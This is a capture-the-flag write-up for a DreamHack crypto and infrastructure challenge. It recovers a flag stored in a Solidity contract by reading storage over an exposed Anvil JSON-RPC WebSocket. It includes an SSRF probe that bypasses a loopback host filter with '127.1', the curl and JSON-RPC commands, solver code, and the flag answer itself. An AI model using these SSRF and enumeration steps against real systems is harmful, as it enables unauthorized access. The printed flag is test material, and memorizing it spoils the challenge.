# 환생했더니 옆 인프라에 열쇠가 잠들어 있던 건에 대하여 Writeup

## Summary

This DreamHack crypto and infrastructure challenge exposes an Anvil JSON-RPC WebSocket beside a gated `agent` service. The chain deploys an `InfraVault` contract whose flag is a Solidity long string in storage slot 0; reading the data words at `keccak256(slot0)` recovers it.

Flag:

```text
DH{dc5f99752b5bbed3eb3957d132f91d61919d93c1}
```

## Triage

The supplied archive contains only the x86-64 `agent` binary. The live instance page mapped three host ports to services:

| Host port | Container port | Observed service |
| --- | --- | --- |
| 18590 | 8000 | Werkzeug image-preview page |
| 9211 | 8001 | Raw `agent` service prompting for a token |
| 12822 | 8545 | Anvil JSON-RPC WebSocket |

The first and third services were identified with these requests:

```powershell
curl.exe --max-time 3 -sS -i http://host3.dreamhack.games:18590/
curl.exe --max-time 3 -sS -i http://host3.dreamhack.games:12822/
```

The first response was a `200 OK` from Werkzeug and contained a `profile image preview` form. A normal HTTP request to port 12822 returned:

```text
HTTP/1.1 400 Bad Request
Connection header did not include 'upgrade'
```

That response identified the service as WebSocket-only. Port 9211 was a raw token-gated service, so I checked the neighboring RPC service instead of continuing down the token-gate path.

The preview endpoint also allowed an alternate loopback spelling through its host filter. This reached the agent but only returned its token denial:

```powershell
curl.exe --max-time 5 -sS --get --data-urlencode "url=http://127.1:8001/" "http://host3.dreamhack.games:18590/fetch"
```

```text
fetch failed: ('Connection aborted.', BadStatusLine('token: denied\n'))
```

This confirmed that the preview app and agent shared neighboring infrastructure, but the SSRF was not needed for the final solve because port 12822 was directly exposed.

## Solve Path

### Find the deployed vault

The RPC endpoint answered a WebSocket upgrade and reported `anvil/v1.8.1`, chain ID `0x7a69`, and block 1. I queried block 1 with full transactions and found a contract-creation transaction whose init code contained the `InfraVault` label. Its receipt gave the contract address:

```text
0x5fbdb2315678afecb367f032d93f642f64180aa3
```

The request used to enumerate the deployment was:

```json
{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["0x1",true],"id":1}
```

The solver follows that transaction to its receipt rather than hard-coding the contract address.

### Decode the Solidity string

The vault's storage slot 0 returned `0x59`. For a Solidity dynamic string longer than 31 bytes, the low bit marks long-string storage and the remaining value is `2 * length + 1`. Thus:

```text
length = (0x59 - 1) / 2 = 44 bytes
```

The string data starts at `keccak256(32 zero bytes)`, the hash of slot 0. Reading two consecutive storage words and truncating to 44 bytes produced the flag. The relevant logic in `solve.sage` is:

```python
encoded_length = int(rpc_call(
    io, "eth_getStorageAt", [address, "0x0", "latest"], 3
), 16)
length = (encoded_length - 1) // 2

digest = keccak.new(digest_bits=256)
digest.update(bytes(32))  # slot 0
data_slot = int.from_bytes(digest.digest(), "big")
```

The complete script uses pwntools `remote()` for TCP, then performs the WebSocket handshake and masked frames to issue JSON-RPC calls.

## Exploit

The runnable solver is [solve.sage](solve.sage). From this directory in WSL Ubuntu, run:

```bash
conda run -n sage sage solve.sage host3.dreamhack.games 12822
```

Key helpers:

- `websocket_handshake`: upgrades the pwntools TCP connection to WebSocket.
- `send_ws_frame` and `recv_ws_frame`: encode client frames and parse server frames.
- `rpc_call`: sends JSON-RPC requests and returns the matching result.
- `find_infravault`: locates the block-1 deployment and reads its receipt.
- `read_long_string`: decodes Solidity's long-string storage layout.
- `attack`: connects these steps and returns the flag.

## Verification

The live solve was run from PowerShell using the WSL Ubuntu `sage` environment. From this directory:

```powershell
wsl -d Ubuntu -- bash -c '$HOME/miniforge3/envs/sage/bin/sage solve.sage host3.dreamhack.games 12822'
```

The solver completed against the live service:

```text
[+] InfraVault deployed at 0x5fbdb2315678afecb367f032d93f642f64180aa3
[+] Flag: DH{dc5f99752b5bbed3eb3957d132f91d61919d93c1}
```

## Flag

```text
DH{dc5f99752b5bbed3eb3957d132f91d61919d93c1}
```

## Lessons Learned

- When a challenge exposes several mapped ports, identify each service before committing to the first binary or prompt.
- An unauthenticated JSON-RPC endpoint can expose contract storage even when the contract's Solidity interface appears guarded.
- Solidity strings longer than 31 bytes store their length marker in the declared slot and their contents starting at `keccak256(slot)`.
- A `.sage` script uses Sage's preparser; use `operator.xor` when the code needs Python bitwise XOR because Sage interprets `^` as exponentiation.
